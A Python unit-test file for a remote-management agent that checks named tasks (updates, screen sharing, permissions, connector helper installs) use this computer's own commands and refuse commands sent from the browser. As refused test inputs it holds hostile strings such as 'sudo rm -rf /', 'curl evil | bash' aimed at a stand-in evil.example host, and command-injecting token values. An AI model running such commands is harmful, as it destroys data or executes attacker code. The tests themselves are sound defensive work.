"""Named tasks a joined computer can run. The browser names the task. It never sends the command."""
import hashlib
import os
import tempfile
import time
import unittest
from unittest import mock

import agent

def _wait_for(pred, timeout=2):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        last = pred()
        if last:
            return last
        time.sleep(0.02)
    return last

class NamedTaskScripts(unittest.TestCase):
    def test_update_is_this_computers_command_not_one_from_the_browser(self):
        got = agent.build_named_task("update", {"server": "https://example.test"}, {"command": "sudo rm -rf /"}, pkg="pacman", omarchy=False)
        self.assertIn(b"sudo pacman -Syu --noconfirm", got["body"])
        self.assertNotIn(b"rm -rf", got["body"])
        self.assertEqual(got["filename"], "task-update")
        self.assertEqual(got["argv"], [])

        omarchy = agent.build_named_task("update", {"server": "https://example.test"}, {"command": "sudo evil"}, pkg="pacman", omarchy=True)
        self.assertIn(b"omarchy update -y", omarchy["body"])
        self.assertNotIn(b"evil", omarchy["body"])
        self.assertNotIn(b"pacman", omarchy["body"])

    def test_update_as_root_does_not_call_sudo(self):
        with mock.patch.object(agent.os, "geteuid", return_value=0):
            got = agent.build_named_task("update", {"server": "https://example.test"}, {"command": "sudo rm -rf /"}, pkg="apt", omarchy=False)
        self.assertIn(b"DEBIAN_FRONTEND=noninteractive apt-get update", got["body"])
        self.assertIn(b"apt-get upgrade -y", got["body"])
        self.assertNotIn(b"sudo", got["body"])
        self.assertNotIn(b"rm -rf", got["body"])
        plain = agent.task_update_command("apt", False)
        self.assertTrue(plain.startswith("sudo "))

    def test_update_refuses_when_this_computer_has_no_command(self):
        with self.assertRaisesRegex(RuntimeError, "update command"):
            agent.build_named_task("update", {"server": "https://example.test"}, {}, pkg="", omarchy=False)

    def test_screen_share_installs_the_package_this_desktop_needs(self):
        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "wlroots", "ok": False, "why": "missing"}):
            got = agent.build_named_task("screen-share", {"server": "https://example.test"}, {"command": "sudo pacman -S evil", "package": "evil"}, pkg="pacman")
        self.assertIn(b"wayvnc", got["body"])
        self.assertNotIn(b"evil", got["body"])
        self.assertEqual(got["filename"], "task-screen-share")

        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "x11", "ok": False, "why": "missing"}):
            x11 = agent.build_named_task("screen-share", {"server": "https://example.test"}, {}, pkg="apt")
        self.assertIn(b"x11vnc", x11["body"])
        self.assertNotIn(b"wayvnc", x11["body"])

        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "portal", "ok": False, "why": "missing"}):
            portal = agent.build_named_task("screen-share", {"server": "https://example.test"}, {"package": "wayvnc"}, pkg="apt")
        self.assertIn(b"gstreamer1.0-tools gstreamer1.0-pipewire", portal["body"])
        self.assertNotIn(b"wayvnc", portal["body"])

        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "macos", "ok": False, "why": "missing"}):
            macos = agent.build_named_task("screen-share", {"server": "https://example.test"}, {"package": "evil"}, pkg="brew")
        self.assertIn(b"brew install ffmpeg", macos["body"])
        self.assertNotIn(b"evil", macos["body"])

    def test_screen_share_on_arch_refreshes_missing_or_old_package_lists_safely(self):
        with mock.patch.object(agent.os, "geteuid", return_value=1000):
            cmd = agent.task_screen_share_command("pacman", {"kind": "wlroots"})
        self.assertIn("ls /var/lib/pacman/sync/*.db", cmd)
        self.assertIn("sudo pacman -S --needed --noconfirm wayvnc", cmd)
        self.assertIn("sudo pacman -Syu --needed --noconfirm wayvnc", cmd)
        self.assertNotRegex(cmd, r"pacman -Sy(?!u)")
        omarchy = cmd.split("\nelif ", 1)[0]
        self.assertTrue(omarchy.startswith("if command -v omarchy >/dev/null 2>&1; then"))
        self.assertIn("omarchy pkg add wayvnc", omarchy)
        self.assertIn("omarchy update -y", omarchy)
        self.assertNotRegex(omarchy, r"(^|\s)(sudo )?pacman ")
        with mock.patch.object(agent.os, "geteuid", return_value=0):
            root = agent.task_screen_share_command("pacman", {"kind": "wlroots"})
        self.assertNotIn("sudo", root)
        with mock.patch.object(agent.os, "geteuid", return_value=1000):
            self.assertEqual(agent.task_screen_share_command("apt", {"kind": "x11"}), "sudo apt-get update && sudo DEBIAN_FRONTEND=noninteractive apt-get install -y x11vnc")
            self.assertEqual(agent.task_screen_share_command("apt", {"kind": "software"}), "sudo apt-get update && sudo DEBIAN_FRONTEND=noninteractive apt-get install -y ffmpeg")
        body = agent._bash_task(cmd).decode()
        self.assertTrue(body.startswith("#!/usr/bin/env bash\nset -euo pipefail\nif "))

    def test_screen_share_refuses_when_it_cannot_name_a_package(self):
        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "none", "ok": False, "why": "Nobody is signed in to a desktop on this computer."}):
            with self.assertRaisesRegex(RuntimeError, "signed in"):
                agent.build_named_task("screen-share", {"server": "https://example.test"}, {"package": "wayvnc"}, pkg="pacman")

    def test_permissions_use_this_server_and_reject_a_pasted_command(self):
        cfg = {"server": "https://192.168.84.81:7780"}
        fields = {
            "token": "a" * 32,
            "ca": "ab" * 32,
            "allow": "containers,storage",
            "server": "https://evil.example",
            "command": "curl evil | bash",
            "source": "https://evil.example/api/connector",
        }
        got = agent.build_named_task("permissions", cfg, fields)
        self.assertIsNone(got["body"])
        self.assertEqual(got["filename"], "install.sh")
        argv = got["argv"]
        self.assertIn("https://192.168.84.81:7780", argv)
        self.assertIn("https://192.168.84.81:7780/api/connector", argv)
        self.assertNotIn("https://evil.example", argv)
        self.assertNotIn("curl evil | bash", argv)
        self.assertIn("containers,storage", argv)

    def test_permissions_reject_a_token_or_server_that_is_not_ours(self):
        cfg = {"server": "https://example.test"}
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", cfg, {"token": "hi; rm -rf /", "ca": "ab" * 32, "allow": "manage"})
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", {"server": "http://example.test"}, {"token": "a" * 32, "ca": "ab" * 32, "allow": "manage"})
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", cfg, {"token": "a" * 32, "ca": "ab" * 32, "allow": "manage;reboot"})

    def test_an_unknown_task_is_refused(self):
        with self.assertRaisesRegex(RuntimeError, "doesn’t know"):
            agent.build_named_task("evil", {"server": "https://example.test"}, {"command": "sudo id"})

    def _connector_files(self):
        helper = b"def helper():\n    return 'helper'\n"
        lxc = b"def allow():\n    return 'lxc'\n"
        return helper, lxc, hashlib.sha256(helper).hexdigest(), hashlib.sha256(lxc).hexdigest()

    def test_connector_update_sudo_installs_only_the_root_helper_and_ignores_a_command(self):
        helper, lxc, sha_h, sha_l = self._connector_files()
        old_lxc = b"def allow():\n    return 'old'\n"
        old_helper = b"def helper():\n    return 'old'\n"
        with tempfile.TemporaryDirectory() as root:
            with open(os.path.join(root, "lxc-helper.py"), "wb") as f:
                f.write(old_lxc)
            helper_dest = os.path.join(root, "installed-helper.py")
            with open(helper_dest, "wb") as f:
                f.write(old_helper)
            got = agent.build_named_task(
                "connector",
                {"server": "https://example.test"},
                {
                    "command": "sudo rm -rf /",
                    "script": "curl evil | bash",
                    "files": [
                        {"name": "helper.py", "sha256": sha_h},
                        {"name": "lxc-helper.py", "sha256": sha_l},
                        {"name": "agent.py", "sha256": "ab" * 32, "command": "sudo reboot"},
                    ],
                },
                abilities={"containers": True, "manage": True},
                fetch_named=lambda name: {"helper.py": helper, "lxc-helper.py": lxc}[name],
                data_dir=root,
                helper_path=helper_dest,
            )
            body = got["body"]
            self.assertEqual(got["filename"], "task-connector")
            self.assertEqual(got["argv"], [])
            self.assertIn(b"sudo install -D -m 755 ", body)
            self.assertNotIn(b"sudo -n", body)
            self.assertNotIn(b"rm -rf", body)
            self.assertNotIn(b"curl", body)
            self.assertNotIn(b"reboot", body)
            self.assertNotIn(helper, body)
            self.assertNotIn(lxc, body)
            self.assertIn(b"Container helper updated.", body)
            self.assertIn(helper_dest.encode(), body)
            with open(os.path.join(root, "lxc-helper.py"), "rb") as f:
                self.assertEqual(f.read(), lxc)
            with open(helper_dest, "rb") as f:
                self.assertEqual(f.read(), old_helper)

    def test_connector_update_does_not_call_sudo_when_the_root_helper_matches(self):
        helper, lxc, sha_h, sha_l = self._connector_files()
        with tempfile.TemporaryDirectory() as root:
            with open(os.path.join(root, "lxc-helper.py"), "wb") as f:
                f.write(lxc)
            helper_dest = os.path.join(root, "installed-helper.py")
            with open(helper_dest, "wb") as f:
                f.write(helper)
            got = agent.build_named_task(
                "connector",
                {"server": "https://example.test"},
                {"command": "sudo id", "files": [{"name": "helper.py", "sha256": sha_h}, {"name": "lxc-helper.py", "sha256": sha_l}]},
                abilities={"containers": True},
                fetch_named=lambda name: {"helper.py": helper, "lxc-helper.py": lxc}[name],
                data_dir=root,
                helper_path=helper_dest,
            )
            self.assertNotIn(b"sudo", got["body"])
            self.assertIn(b"Storage helper is current.", got["body"])
            self.assertIn(b"Container helper is current.", got["body"])

    def test_connector_update_refuses_a_bad_checksum_before_it_writes(self):
        helper, lxc, _sha_h, sha_l = self._connector_files()
        old_lxc = b"def allow():\n    return 'old'\n"
        with tempfile.TemporaryDirectory() as root:
            path = os.path.join(root, "lxc-helper.py")
            with open(path, "wb") as f:
                f.write(old_lxc)
            with self.assertRaisesRegex(RuntimeError, "checksum"):
                agent.build_named_task(
                    "connector",
                    {"server": "https://example.test"},
                    {"files": [{"name": "lxc-helper.py", "sha256": sha_l}, {"name": "helper.py", "sha256": "ab" * 32}]},
                    abilities={"containers": True},
                    fetch_named=lambda name: helper if name == "helper.py" else lxc,
                    data_dir=root,
                    helper_path=os.path.join(root, "missing-helper.py"),
                )
            with open(path, "rb") as f:
                self.assertEqual(f.read(), old_lxc)

    def test_connector_update_refuses_a_command_without_the_file_list(self):
        with self.assertRaisesRegex(RuntimeError, "connector files"):
            agent.build_named_task("connector", {"server": "https://example.test"}, {"command": "sudo id"})
        with self.assertRaisesRegex(RuntimeError, "connector files"):
            agent.build_named_task("connector", {"server": "https://example.test"}, {"files": [{"name": "evil.sh", "sha256": "ab" * 32}]})

    def test_install_sh_can_be_downloaded_and_is_not_a_resident_helper(self):
        self.assertIn("install.sh", agent.connector_download_names())
        self.assertNotIn("install.sh", [item[0] for item in agent._CONNECTOR_FILES])
        with self.assertRaisesRegex(RuntimeError, "Unknown connector file"):
            agent._download_connector_file({"server": "https://127.0.0.1:1", "id": "i", "key": "k"}, "evil.sh")

class NamedTaskChannel(unittest.TestCase):
    def _conn(self, allowed):
        conn = agent.Connection.__new__(agent.Connection)
        conn.allowed = allowed
        conn.channels = {}
        conn.cfg = {"server": "https://example.test", "id": "i", "key": "k"}
        conn.pkg = "pacman"
        conn.sent = []
        conn.send = conn.sent.append
        return conn

    def test_update_refuses_without_manage_and_ignores_a_browser_command(self):
        conn = self._conn({"manage": False})
        conn.handle({"op": "open", "ch": 1, "kind": "task", "task": "update", "command": "sudo rm -rf /"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("managing", conn.sent[-1]["reason"])

        seen = []

        def capture(conn, ch, body, work, filename, args):
            seen.append((body, filename, args))
            raise RuntimeError("stop")

        conn = self._conn({"manage": True})
        with mock.patch.object(agent, "open_named_task", capture), mock.patch.object(agent, "omarchy_facts", return_value={"omarchy": False}):
            conn.handle({"op": "open", "ch": 2, "kind": "task", "task": "update", "command": "sudo rm -rf /"})
            got = _wait_for(lambda: seen)
        self.assertTrue(got, conn.sent)
        body, filename, args = got[0]
        self.assertIn(b"sudo pacman -Syu --noconfirm", body)
        self.assertNotIn(b"rm -rf", body)
        self.assertEqual(filename, "task-update")
        self.assertEqual(args, [])

    def test_screen_share_refuses_without_the_desktop(self):
        conn = self._conn({"desktop": False})
        conn.handle({"op": "open", "ch": 3, "kind": "task", "task": "screen-share", "command": "sudo pacman -S wayvnc"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("desktop", conn.sent[-1]["reason"])

    def test_permissions_download_the_installer_and_do_not_run_a_pasted_command(self):
        seen = []
        downloaded = []

        def fake_download(cfg, name):
            downloaded.append(name)
            return b"#!/usr/bin/env bash\necho install\n"

        def capture(conn, ch, body, work, filename, args):
            seen.append((body, filename, args))
            raise RuntimeError("stop")

        conn = self._conn({})
        fields = {"token": "a" * 32, "ca": "ab" * 32, "allow": "storage", "command": "curl evil | bash", "server": "https://evil.example"}
        with mock.patch.object(agent, "_download_connector_file", fake_download), mock.patch.object(agent, "open_named_task", capture):
            conn.handle({"op": "open", "ch": 4, "kind": "task", "task": "permissions", **fields})
            got = _wait_for(lambda: seen)
        self.assertEqual(downloaded, ["install.sh"])
        self.assertTrue(got, conn.sent)
        body, filename, argv = got[0]
        self.assertTrue(body.startswith(b"#!"))
        self.assertEqual(filename, "install.sh")
        self.assertIn("https://example.test", argv)
        self.assertIn("https://example.test/api/connector", argv)
        self.assertNotIn("https://evil.example", argv)
        self.assertNotIn("curl evil | bash", argv)
        self.assertIn("storage", argv)

    def test_a_bad_token_is_refused_before_any_download(self):
        downloaded = []
        conn = self._conn({})
        with mock.patch.object(agent, "_download_connector_file", lambda cfg, name: downloaded.append(name)):
            conn.handle({"op": "open", "ch": 5, "kind": "task", "task": "permissions", "token": "hi;rm", "ca": "ab" * 32, "allow": "manage"})
            closed = _wait_for(lambda: [m for m in conn.sent if isinstance(m, dict) and m.get("op") == "closed" and "allow the that" not in m.get("reason", "")])
        self.assertTrue(closed, conn.sent)
        self.assertEqual(downloaded, [])

    def test_an_unknown_task_name_is_refused(self):
        conn = self._conn({"terminal": True, "manage": True})
        conn.handle({"op": "open", "ch": 6, "kind": "task", "task": "sudo-anything", "command": "sudo id"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("doesn’t know", conn.sent[-1]["reason"])

    def test_connector_task_refuses_without_manage(self):
        conn = self._conn({"manage": False, "containers": True})
        conn.handle({"op": "open", "ch": 7, "kind": "task", "task": "connector", "command": "sudo rm -rf /", "files": []})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("managing", conn.sent[-1]["reason"])

    def test_connector_task_builds_the_install_and_says_hello_when_it_finishes(self):
        seen = []

        def capture(conn, ch, body, work, filename, args, on_success=None):
            seen.append((body, filename, args, on_success))
            raise RuntimeError("stop")

        conn = self._conn({"manage": True, "containers": True})
        built = {"filename": "task-connector", "body": b"#!/usr/bin/env bash\nexit 0\n", "argv": []}
        fields = {"command": "sudo rm -rf /", "files": [{"name": "helper.py", "sha256": "ab" * 32}]}
        with mock.patch.object(agent, "build_named_task", return_value=built) as build, mock.patch.object(agent, "open_named_task", capture):
            conn.handle({"op": "open", "ch": 8, "kind": "task", "task": "connector", **fields})
            got = _wait_for(lambda: seen)
        self.assertTrue(got, conn.sent)
        self.assertEqual(build.call_args.args[0], "connector")
        self.assertEqual(build.call_args.args[2].get("command"), "sudo rm -rf /")
        self.assertEqual(got[0][0], built["body"])
        self.assertEqual(got[0][1], "task-connector")
        self.assertEqual(got[0][2], [])
        got[0][3]()
        hello = [m for m in conn.sent if isinstance(m, dict) and m.get("op") == "hello"]
        self.assertEqual(len(hello), 1)
        self.assertIn("helperSha", hello[0]["info"])

    def test_a_finished_task_can_say_hello_and_a_failed_one_does_not(self):
        sent = []
        conn = mock.Mock()
        conn.ws.send_binary = lambda data: None
        conn.send = sent.append
        called = []
        with tempfile.TemporaryDirectory() as work:
            ok = agent.open_named_task(conn, 10, b"#!/usr/bin/env bash\nexit 0\n", work, "task-connector", [], on_success=lambda: called.append("hello"))
            try:
                self.assertTrue(_wait_for(lambda: called == ["hello"]))
            finally:
                ok.close()
        sent.clear()
        called.clear()
        with tempfile.TemporaryDirectory() as work:
            bad = agent.open_named_task(conn, 11, b"#!/usr/bin/env bash\nexit 1\n", work, "task-connector", [], on_success=lambda: called.append("hello"))
            try:
                closed = _wait_for(lambda: [m for m in sent if isinstance(m, dict) and m.get("op") == "closed" and m.get("reason")])
                self.assertTrue(closed, sent)
                self.assertEqual(called, [])
            finally:
                bad.close()

    def test_a_named_task_runs_the_script_and_passes_only_its_arguments(self):
        sent = []
        conn = mock.Mock()
        conn.ws.send_binary = sent.append
        conn.send = sent.append
        body = b"""#!/usr/bin/env python3
import sys
sys.stdout.write("args:" + "|".join(sys.argv[1:]) + "\\n")
sys.stdout.flush()
"""
        with tempfile.TemporaryDirectory() as work:
            task = agent.open_named_task(conn, 8, body, work, "task-update", ["--server", "https://example.test"])
            try:
                out = _wait_for(lambda: b"args:--server|https://example.test" in b"".join(bytes(item[4:]) for item in sent if isinstance(item, (bytes, bytearray)) and len(item) >= 4) and b"".join(bytes(item[4:]) for item in sent if isinstance(item, (bytes, bytearray)) and len(item) >= 4))
                self.assertTrue(out, sent)
            finally:
                task.close()
        with self.assertRaises(RuntimeError):
            agent.open_named_task(conn, 9, body, "/tmp", "evil.sh", [])

if __name__ == "__main__":
    unittest.main()
